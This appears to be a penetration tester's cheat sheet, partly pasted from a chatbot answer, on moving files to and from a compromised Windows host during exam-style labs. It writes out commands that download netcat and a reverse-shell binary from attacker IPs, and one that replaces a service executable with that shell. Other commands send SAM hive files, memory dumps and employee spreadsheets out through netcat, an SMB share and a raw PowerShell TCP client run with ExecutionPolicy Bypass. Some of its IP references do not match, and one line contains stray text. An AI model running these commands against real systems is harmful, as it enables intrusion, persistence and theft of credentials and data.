
```
iwr -uri http://10.10.110.100:7777/Scripts/nc64.exe -OutFile 'nc.exe'
```
```
iwr -uri http://192.168.45.184:8000/OSCP_C/192.168.144.155/shell.exe -OutFile 'C:\Program Files\MilleGPG5\GPGService.exe'
```


### **1️⃣ SMB Share (Fastest & Recommended)**

If your **Kali machine has an SMB server**, you can copy the dump file **directly** from Windows to your local machine.

#### From WIndows to KALI
On Kali:

```
nc -lvnp 9001 > EnterpriseService.exe
```

On victim:
```
type C:\Services\EnterpriseService.exe | nc.exe 192.168.45.184 9001
```

#### **🔹 Step 1: Start SMB Server on Kali**

bash

CopyEdit

`impacket-smbserver share $(pwd) -smb2support`

This creates an SMB share in your **current directory**.

#### **🔹 Step 2: Copy the File from Windows to Kali**

On **Evil-WinRM**, run:

powershell

CopyEdit

`copy C:\Services\sam.sv \\192.168.45.184\share\`

**Replace `10.10.14.1` with your Kali IP.**

✅ **Now the file is in your Kali machine.**  
✅ **Faster than `download` in Evil-WinRM.**

----
### SMB with AUTH

---

### **2️⃣ PowerShell HTTP Server (If SMB Doesn't Work)**

Start a **Python HTTP server** on Kali and **use PowerShell to download the file**.

#### **🔹 Step 1: Start a Web Server on Kali**

bash

CopyEdit

`python3 -m http.server 8000`

This serves files **from your current directory**.

#### **🔹 Step 2: Transfer File from Windows**

On **Evil-WinRM**, run:


```powershell
Invoke-WebRequest -Uri "http://10.10.16.222:80/Scripts/RunasCs.exe" -OutFile "nc.exe"
```

**Replace `10.10.14.1` with your Kali IP.**


✅ **Fast, works if SMB is blocked.**  
✅ **Uses HTTP instead of SMB.**

---

### **3️⃣ Netcat (NC) for RAW Transfer (If SMB & HTTP Are Blocked)**

Netcat **transfers data raw over TCP**, making it **fast for large files**.

#### **🔹 Step 1: Start Listener on Kali**


```bash
nc -lvp 4444 > firefox_dump.dmp
```


This **listens for incoming data** on **port 4444**.

#### **🔹 Step 2: Send File from Windows**

On **Evil-WinRM**, run:

```powershell
$client = New-Object System.Net.Sockets.TcpClient("10.10.16.222", 80); 
$stream = $client.GetStream();
$bytes = [System.IO.File]::ReadAllBytes("C:\Users\katwamba\Desktop\employee_backup.xlsx"); 
$stream.Write($bytes, 0, $bytes.Length); mc 
$stream.Close(); 
$client.Close();
```
## Powershell Alt
```powershell
powershell -ExecutionPolicy Bypass -NoLogo -NonInteractive -Command "$client = New-Object System.Net.Sockets.TcpClient('10.10.14.115', 7777); $stream = $client.GetStream(); $bytes = [System.IO.File]::ReadAllBytes('C:\Users\katwamba\Desktop\employee_backup.xlsx'); $stream.Write($bytes, 0, $bytes.Length); $stream.Close(); $client.Close();"
```

**Replace `10.10.14.1` with your Kali IP.**

✅ **Works even if SMB & HTTP are blocked.**  
✅ **Transfers large files faster than `download`.**

---

### **4️⃣ Evil-WinRM `download` (Slowest)**

If all else fails, use:

powershell

CopyEdit

`download C:\Users\Chase\Desktop\firefox_dump.dmp`

⚠️ **Very slow for large files.**  
⚠️ **Use only if other methods fail.**